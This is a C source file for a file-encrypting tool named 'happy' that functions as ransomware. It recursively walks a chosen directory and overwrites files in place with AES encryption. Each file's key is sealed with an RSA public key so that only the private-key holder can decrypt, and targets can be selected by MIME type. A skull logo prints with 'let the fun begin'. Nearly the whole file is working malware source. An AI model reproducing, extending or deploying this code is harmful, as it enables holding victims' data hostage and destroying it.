/* 2025-02-17 6:51
 * happy.c 
 *
 * For each file generate random sequence for otp encryption. 
 * Generated sequence must be the same length as file. 
 * This generated sequence then must be encrypted with 
 * server's public key and placed to the log file for 
 * further decryption.
 *
 * Actually this method will produce very huge keys if the 
 * file takes a lot of place. 
 * 
 * Okay never mind...
 */

#include <time.h>
#include <stdio.h>
#include <fcntl.h>
#include <errno.h>
#include <stddef.h>
#include <stdint.h>
#include <dirent.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <assert.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/cdefs.h>
#include <linux/limits.h>
#include <openssl/evp.h>
#include <openssl/bio.h>
#include <openssl/types.h>
#include <openssl/crypto.h>

#include "happy.h"
#include "queue/queue.h"
#include "ftype/ftype.h"
#include "crypt/rsa_crypt.h"
#include "segment/segment.h"
#include "crypt/aes_crypt.h"
#include "logger/logger.h"

#define ARRAY_SIZE(arr) (sizeof(arr) / sizeof((arr)[0]))
#define CHUNK_SIZE 4096 * 4096 
#define LOG_FILE "happy.log"
#define PUBLIC_PEM  "public.pem"
#define PRIVATE_PEM "private.pem"
#define reconstruct_path(d, b, p) \
  snprintf(d, PATH_MAX, "%s/%s", b, p) 

#define chomp(x) do {      \
  x[strcspn(x, "\n")] = 0; \
} while(0) 

__attribute_maybe_unused__ static const char g_logo[] = {
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x75, 0x75, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 
  0x75, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x75, 0x75, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x75, 0x75, 0x0a, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x75, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x75, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x75, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x75, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x75, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 
  0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x75, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x20, 0x20, 
  0x20, 0x2a, 0x24, 0x24, 0x24, 0x2a, 0x20, 0x20, 0x20, 
  0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x0a, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x2a, 0x24, 
  0x24, 0x24, 0x24, 0x2a, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x75, 0x24, 0x75, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x0a, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x24, 0x24, 
  0x24, 0x75, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x75, 0x24, 0x75, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x75, 0x24, 0x24, 0x24, 0x0a, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x24, 0x24, 0x24, 0x75, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x75, 0x24, 0x24, 
  0x24, 0x75, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x75, 
  0x24, 0x24, 0x24, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x2a, 0x24, 0x24, 0x24, 0x24, 
  0x75, 0x75, 0x24, 0x24, 0x24, 0x20, 0x20, 0x20, 0x24, 
  0x24, 0x24, 0x75, 0x75, 0x24, 0x24, 0x24, 0x24, 0x2a, 
  0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x2a, 0x20, 0x20, 0x20, 0x2a, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x2a, 0x0a, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x75, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x0a, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x75, 0x24, 0x2a, 0x24, 0x2a, 
  0x24, 0x2a, 0x24, 0x2a, 0x24, 0x2a, 0x24, 0x2a, 0x24, 
  0x75, 0x0a, 0x20, 0x20, 0x75, 0x75, 0x75, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x24, 0x24, 0x75, 
  0x24, 0x20, 0x24, 0x20, 0x24, 0x20, 0x24, 0x20, 0x24, 
  0x75, 0x24, 0x24, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x75, 0x75, 0x75, 0x0a, 0x20, 0x20, 0x75, 0x24, 
  0x24, 0x24, 0x24, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x24, 0x75, 
  0x24, 0x75, 0x24, 0x24, 0x24, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x75, 0x24, 0x24, 0x24, 0x24, 0x0a, 
  0x20, 0x20, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x75, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x2a, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x75, 0x75, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x0a, 0x75, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x75, 
  0x20, 0x20, 0x20, 0x20, 0x2a, 0x2a, 0x2a, 0x2a, 0x2a, 
  0x20, 0x20, 0x20, 0x20, 0x75, 0x75, 0x75, 0x75, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x0a, 
  0x24, 0x24, 0x24, 0x24, 0x2a, 0x2a, 0x2a, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 
  0x75, 0x75, 0x20, 0x20, 0x20, 0x75, 0x75, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x2a, 
  0x2a, 0x24, 0x24, 0x24, 0x2a, 0x0a, 0x20, 0x2a, 0x2a, 
  0x2a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x2a, 0x2a, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x75, 0x75, 0x20, 0x2a, 0x2a, 0x24, 0x2a, 
  0x2a, 0x2a, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x75, 0x75, 0x75, 0x75, 0x20, 
  0x2a, 0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x75, 0x75, 0x75, 0x0a, 0x20, 0x75, 
  0x24, 0x24, 0x24, 0x75, 0x75, 0x75, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x75, 0x75, 0x20, 
  0x2a, 0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x75, 0x75, 0x75, 0x24, 0x24, 
  0x24, 0x0a, 0x20, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x2a, 0x2a, 0x2a, 0x2a, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x2a, 0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x24, 
  0x24, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x0a, 0x20, 0x20, 
  0x20, 0x2a, 0x24, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x2a, 0x2a, 0x24, 0x24, 0x24, 0x24, 
  0x2a, 0x2a, 0x0a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x24, 
  0x24, 0x24, 0x2a, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 0x20, 
  0x20, 0x24, 0x24, 0x24, 0x24, 0x2a, 0x00
};

int g_verbose = 0;
static uint8_t     g_formats_n;
static ino_t       g_inode;
static magic_t     g_magic;
static FILE       *g_log_fp;
static const char *g_selected_formats[MAX_SELECTIONS];

/*
 * $ ldd ./happy
 *   linux-vdso.so.1 (0x00007382eab1c000)
 *   libcrypto.so.3 => /usr/lib/libcrypto.so.3 (0x00007382ea600000)
 *   libssl.so.3 => /usr/lib/libssl.so.3 (0x00007382ea524000)
 *   libc.so.6 => /usr/lib/libc.so.6 (0x00007382ea332000)
 *   /lib64/ld-linux-x86-64.so.2 => /usr/lib64/ld-linux-x86-64.so.2 (0x00007382eab1e000)
*/
const char *const paths_to_exclude[] = {
  ".",
  "..",
}; 

const char *const files_to_exclude[] = {
  LOG_FILE,
  PUBLIC_PEM,
  PRIVATE_PEM,
};

static inline __attribute__((always_inline)) void 
*vmalloc(size_t n){
  void *b = malloc(n);
  assert(b != NULL && "malloc failed");
#ifdef DEBUG
  printf("allocated @ %p\n", b);
#endif
  return b;
}

static void 
happy_log(char *path){
  fwrite(path, sizeof(char), strlen(path), g_log_fp);
  fputc('\n', g_log_fp);
}

static int 
happy_filter(const struct dirent *entry){
  /* only regular files and directories are allowed */
  if(!(entry->d_type == DT_REG || entry->d_type == DT_DIR)) return 0;

  for(size_t i = 0; i < ARRAY_SIZE(paths_to_exclude); i++){
    if(!strcmp(entry->d_name, paths_to_exclude[i])) return 0;
  }
  for(size_t i = 0; i < ARRAY_SIZE(files_to_exclude); i++){
    if(strstr(entry->d_name, files_to_exclude[i])) return 0;
  }

  return 1;
}

static int 
happy_filter_fmt(const char *path){
  for(uint8_t i = 0; i < g_formats_n; i++)
    if(strcmp(ftype_get_filetype(g_magic, path), g_selected_formats[i]) == 0) return 0;
  return 1;
}

static size_t 
happy_get_filesize(FILE *fp){
  size_t fsize = 0;
  struct stat buffer;
  if(fstat(fileno(fp), &buffer) != 0){
    VERBOSE(logger_fatal(__func__, "fstat: %s", strerror(errno)));
  }

  fsize = buffer.st_size;
  return fsize;
}

static keyiv_t* 
happy_file_encrypt(FILE *fp_r, FILE *fp_w, size_t fsize){
  segment_t *reserved, *main, *first;
  queue_t *queue;
  keyiv_t * keyiv;
  size_t read_pos = 0, write_pos = 0;

  keyiv = aes_keyiv_init();
  assert(keyiv != NULL && "keyiv generation failed");

#ifdef DEBUG
  puts("iv:");
  BIO_dump_fp(stdout, keyiv->iv, AES_IV_SIZE);
  puts("key:");
  BIO_dump_fp(stdout, keyiv->key, AES_KEY_SIZE);
#endif

  queue = queue_init();
  first = segment_read_and_encrypt(fp_r, CHUNK_SIZE, keyiv);
  if(first == NULL){
    VERBOSE(logger_fatal(__func__, "segment_read_and_encrypt returned NULL"));
    goto cleanup;
  }
  read_pos += first->original_length;
  queue_push(queue, first);
#ifdef DEBUG
  queue_print(queue);
#endif

  do{

    while((write_pos + queue->head->segment->encrypted_length) > read_pos){
      reserved = segment_read_and_encrypt(fp_r, CHUNK_SIZE, keyiv);
      if(reserved == NULL){
      /* 
       * no more data to read from file
       * just write what's left in the queue
       */
        for(size_t i = queue->size; i > 0; i--){
          main = queue_pop(queue);
#ifdef DEBUG
          segment_print(main);
#endif
          write_pos += segment_write(fp_w, main);
          segment_free(main);
        }
        break;
      }
      read_pos += reserved->original_length;
      queue_push(queue, reserved); 
    }

    /* 
     * if we are here, it means that we can grab data from 
     * queue and safely write it to the file               
     */ 
    reserved = queue_pop(queue);
    if(reserved == NULL) break;
    write_pos += segment_write(fp_w, reserved);
    segment_free(reserved);

  } while(read_pos <= fsize);


cleanup:
  queue_free(queue);
  return keyiv;
}

void 
happy_write_trailing(FILE *fp_w, keyiv_t *keyiv, EVP_PKEY *key){
  uint8_t *encrypted;
  size_t encrypted_len;

  assert(
    rsa_encrypt(
      key, 
      &encrypted, 
      &encrypted_len, 
      (uint8_t*)keyiv, 
      sizeof(keyiv_t)) != 0 &&
      "keyiv encryption failed"
  );

#ifdef DEBUG
  puts("ecrypted keyiv:");
  BIO_dump_fp(stdout, encrypted, encrypted_len);
#endif
  /* header */
  fwrite(TRAILING_MAGIC, sizeof(uint8_t), sizeof(TRAILING_MAGIC) - 1, fp_w);

  /* length */ 
  fwrite(&encrypted_len, sizeof(size_t), 1, fp_w);
  
  /* data */
  fwrite(encrypted, sizeof(uint8_t), encrypted_len, fp_w);
  OPENSSL_free(encrypted);
}

/* 
 * recursively goes starting from the
 * root directory specified as an argument
 * and encrypts every entry it encounters.
 * It also saves the encrypted file paths in the 
 * happy.log file, so that we can decrypt it later.
 */
static void 
happy_encrypt(EVP_PKEY *key, const char *path)
{
  struct dirent **dir;
  char base_path[PATH_MAX - 256];
  char temp_path[PATH_MAX];
  char temp_path2[PATH_MAX];
  FILE *fp_r, *fp_w;
  keyiv_t *keyiv;
  size_t fsize;
  int n;

  assert(path != NULL && "null pointer");
  assert(*path != '\0' && "null string");

  if(realpath(path, base_path) == NULL){
    VERBOSE(logger_fatal(__func__, "realpath: %s", strerror(errno)));
    return;
  }

  if((n = scandir(base_path, &dir, happy_filter, NULL)) == -1){
    VERBOSE(logger_fatal(__func__, "scandir: %s", strerror(errno)));
    goto cleanup;
  }

  while(n--){

    if(dir[n]->d_type == DT_DIR){
      reconstruct_path(temp_path2, 
                       base_path, 
                       dir[n]->d_name);
      free(dir[n]);
      happy_encrypt(key, temp_path2);
      continue;
    }
    else if(dir[n]->d_type == DT_REG){
      reconstruct_path(temp_path, 
                       base_path, 
                       dir[n]->d_name);

      free(dir[n]);

      if(g_formats_n > 0){
        if(happy_filter_fmt(temp_path) != 0) 
          continue;
      }

      fp_r = fopen(temp_path, "rb");
      fp_w = fopen(temp_path, "rb+");
      if(fp_r == NULL || fp_w == NULL){
        VERBOSE(logger_fatal(__func__, "fopen: %s", strerror(errno)));
        goto cleanup;
      }

      if((fsize = happy_get_filesize(fp_r)) == 0)
        /* empty file */
        goto cleanup;

      VERBOSE(logger_log(__func__, "encrypting %s", temp_path));

      /* 
       * encrypt keyiv using rsa pubkey and
       * save it to the file that will be used for the 
       * later decryption
       */
      keyiv = happy_file_encrypt(fp_r, fp_w, fsize);
      if(keyiv == NULL){
        VERBOSE(logger_fatal(__func__, "happy_file_encrypt returned NULL"));
        goto cleanup;
      }
      happy_write_trailing(fp_w, keyiv, key);
      happy_log(temp_path);
    
cleanup:
      fclose(fp_r);
      fclose(fp_w);
      aes_keyiv_free(keyiv);
    }
  }
  free(dir);
}

static void 
happy_file_decrypt(FILE *fp_r, FILE *fp_w, keyiv_t *keyiv)
{
  uint8_t *decrypted;
  int decrypted_len;

  if(g_verbose){
    logger_log(__func__, "decrypted iv:");
    BIO_dump_fp(stdout, keyiv->iv, AES_IV_SIZE);
    logger_log(__func__, "decrypted key:");
    BIO_dump_fp(stdout, keyiv->key, AES_KEY_SIZE);
  }

  while((decrypted = segment_read_and_decrypt(fp_r, &decrypted_len, keyiv)) != NULL){
    fwrite(decrypted, sizeof(uint8_t), decrypted_len, fp_w);
    free(decrypted);
  }
  ftruncate(fileno(fp_w), ftell(fp_w));
}

/* 
 * decrypts every file by path that was 
 * fetched from happy.log
 * if happy.log wasn't found
 * we fallback to the file extension ".happy"
 */
static void 
happy_decrypt(EVP_PKEY *key){
  int key_size = EVP_PKEY_size(key);
  FILE *fp_r, *fp_w;
  char temp_path[PATH_MAX]; 
  uint8_t *decrypted;
  size_t decrypted_len;
  keyiv_t *keyiv;

  /* encrypted keyiv */
  uint8_t keyiv_header[sizeof(TRAILING_MAGIC) - 1];
  size_t  keyiv_len; 
  uint8_t keyiv_buffer[key_size];

  while(fgets(temp_path, FILENAME_MAX, g_log_fp) != NULL){
    chomp(temp_path);

    fp_r = fopen(temp_path, "rb");
    fp_w = fopen(temp_path, "rb+");
    if(fp_r == NULL || fp_w == NULL){
      /* 
       * Actually this is a pretty critical section. 
       * We just MUST be able to open this file again,
       * because i have no idea how could you encrypt the 
       * file once and then unable to open it again.
       *
       * Well, yea, there is a chance that somebody changes the ownership 
       * after the encryption process, but it's not the encryptor's fault.
       */
      VERBOSE(logger_fatal(__func__, "fopen: %s", strerror(errno)));
      continue;
    }

    VERBOSE(logger_log(__func__, "decrypting %s", temp_path));

    fseek(fp_r, -(key_size + sizeof(size_t) + sizeof(TRAILING_MAGIC) - 1), SEEK_END);
    
    /* header */
    fread(keyiv_header, sizeof(uint8_t), sizeof(TRAILING_MAGIC) - 1, fp_r);

    if(strncmp((const char*)keyiv_header, TRAILING_MAGIC, sizeof(TRAILING_MAGIC) - 1) != 0){
      VERBOSE(logger_fatal(__func__, "bad magic for keyiv"));
      continue;
    }

    /* length */ 
    fread(&keyiv_len, sizeof(size_t), 1, fp_r);
    
    /* data */
    fread(keyiv_buffer, sizeof(uint8_t), keyiv_len, fp_r);

    rewind(fp_r);

    /* now decrypt it */
    rsa_decrypt(key, &decrypted, &decrypted_len, keyiv_buffer, keyiv_len);
    keyiv = (keyiv_t*)decrypted;
    happy_file_decrypt(fp_r, fp_w, keyiv);

    fclose(fp_r);
    fclose(fp_w);
    OPENSSL_free(decrypted);
  }
}

static int 
happy_set_self_inode(char *path){
  int fd;
  struct stat self_stat;
  fd = open(path, O_RDONLY);
  VERBOSE(logger_log(__func__, "setting self inode"));

  if(fd < 0){
    VERBOSE(logger_fatal(__func__, "open: %s", strerror(errno)));
    perror("open");
    return 0;
  }

  /* 
   * no need for lstat, because
   * we are getting the inode number 
   * for the executable itself
   */
  if(fstat(fd, &self_stat) < 0){
    VERBOSE(logger_fatal(__func__, "fstat: %s", strerror(errno)));
    close(fd);
    return 0;
  }

  g_inode = self_stat.st_ino;
  return 1;
}

static FILE*
happy_open_key(crypt_mode_t mode){
  FILE *fp = NULL;
  switch (mode) {
    case M_DECRYPT:
      VERBOSE(logger_log(__func__, "opening private key"));
      fp = fopen(PRIVATE_PEM, "r");
      if(fp == NULL) 
        VERBOSE(logger_fatal(__func__, "fopen: %s", strerror(errno)));
      break;
    case M_ENCRYPT:
      VERBOSE(logger_log(__func__, "opening public key"));
      fp = fopen(PUBLIC_PEM, "r");
      if(fp == NULL) 
        VERBOSE(logger_fatal(__func__, "fopen: %s", strerror(errno)));
      break;
    default:
      return NULL;
  }
  return fp;
}

static int  
happy_init_logger(crypt_mode_t mode){
  VERBOSE(logger_log(__func__, "initializing file logger"));
  if(mode == M_ENCRYPT)
   // zero out the file if it has some contents already
    g_log_fp = fopen(LOG_FILE, "w"); 
  else 
    g_log_fp = fopen(LOG_FILE, "r"); 

  if(g_log_fp == NULL){
    VERBOSE(logger_fatal(__func__, "fopen: %s", strerror(errno)));
    return 0;
  }
  return 1;
}

void 
happy_help(char *path, int status){
  puts("happy help menu:");
  puts(" -h\t\tshows this help menu");
  puts(" -d\t\tswitches the mode to decryption");
  puts(" -e\t\tswitches the mode to encryption");
  puts(" -v\t\tverbose output");
  puts(" -r [path]\tprovides the root path");
  puts(" -f [mime]\tprovides file formats to encrypt\n\t\treference: https://www.iana.org/assignments/media-types/media-types.txt");
  printf("\n example: %s -e -r /home/root/Documents -f application/pdf -f image/gif\n", path);
  exit(status);
}

static void 
happy_usage(char *path, const char *reason, int status){
  puts("usage:");  
  printf("%s [-hdev] [-r root] [-f format]\n", path);
  puts(reason);
  exit(status);
}

int 
main(int argc, char **argv){
  FILE *fp = NULL;
  const char *root = NULL;
  int opt, status = EXIT_FAILURE;
  EVP_PKEY *key = NULL;
  crypt_mode_t mode = M_UNDEFINED;

  /* not sure if this is even possible */
  if(argc < 1)
    return status;

  while ((opt = getopt(argc, argv, "vhder:f:")) != -1) {
    switch (opt) {
      case 'v':
        g_verbose = 1;
        break;
      case 'h':
        happy_help(argv[0], status);
        break;
      case 'd': 
        mode = M_DECRYPT;
        break;
      case 'e':
        mode = M_ENCRYPT;
        break;
      case 'r':
        root = optarg;
        break;
      case 'f':
        assert(g_formats_n < MAX_SELECTIONS && "255 file format limit is reached");
        g_selected_formats[g_formats_n++] = optarg;
        break;

      default:
        happy_usage(argv[0], "unknown option", status);
    }
  }

  if(mode == M_UNDEFINED)               happy_usage(argv[0], "mode option is required", status);
  if(root == NULL && mode == M_ENCRYPT) happy_usage(argv[0], "root path is required", status);

  if(happy_set_self_inode(argv[0]) == 0){
    VERBOSE(logger_fatal(__func__, "failed to set self inode"));
    status = EXIT_FAILURE;
    goto cleanup;
  }

  if(happy_init_logger(mode) == 0){
    VERBOSE(logger_fatal(__func__, "failed to initialize file logger"));
    status = EXIT_FAILURE;
    goto cleanup;
  }
  
  if((fp = happy_open_key(mode)) == NULL){
    VERBOSE(logger_fatal(__func__, "failed to open pem key file"));
    status = EXIT_FAILURE;
    goto cleanup;
  }

  if((key = rsa_init_key(fp, mode)) == NULL){
    VERBOSE(logger_fatal(__func__, "failed to initialize key"));
    status = EXIT_FAILURE;
    goto cleanup;
  }

  if(g_formats_n > 0){
    if((g_magic = ftype_init()) == NULL){
      VERBOSE(logger_fatal(__func__, "failed to initialize magic"));
      status = EXIT_FAILURE;
      goto cleanup;
    }

    VERBOSE(logger_log(__func__, "selected formats: %u", g_formats_n));
    for(uint8_t i = 0; i < g_formats_n; i++)
      VERBOSE(logger_log(__func__, "%s", g_selected_formats[i]));
  }
  else
    VERBOSE(logger_warn(__func__, "you didn't provide -f option which means that ALL formats are gonna be encrypted"));

  if(g_verbose){
    putchar('\n');
    puts(g_logo);
    putchar('\n');
    logger_log(__func__, "let the fun begin");
    sleep(2);
  }

  switch (mode) {
    case M_DECRYPT:
      VERBOSE(logger_log(__func__, "selected mode: M_DECRYPT"));
      happy_decrypt(key);
      break;
    case M_ENCRYPT: 
      VERBOSE(logger_log(__func__, "selected mode: M_ENCRYPT"));
      happy_encrypt(key, root);
      break;
    default:
      /* nothing */
      goto cleanup;
  }

  status = EXIT_SUCCESS;

cleanup:
  if(fp)       fclose(fp);
  if(g_log_fp) fclose(g_log_fp);

  EVP_PKEY_free(key);
  magic_close(g_magic);

  VERBOSE(logger_log(__func__, "bye bye..."));
  return status;
}
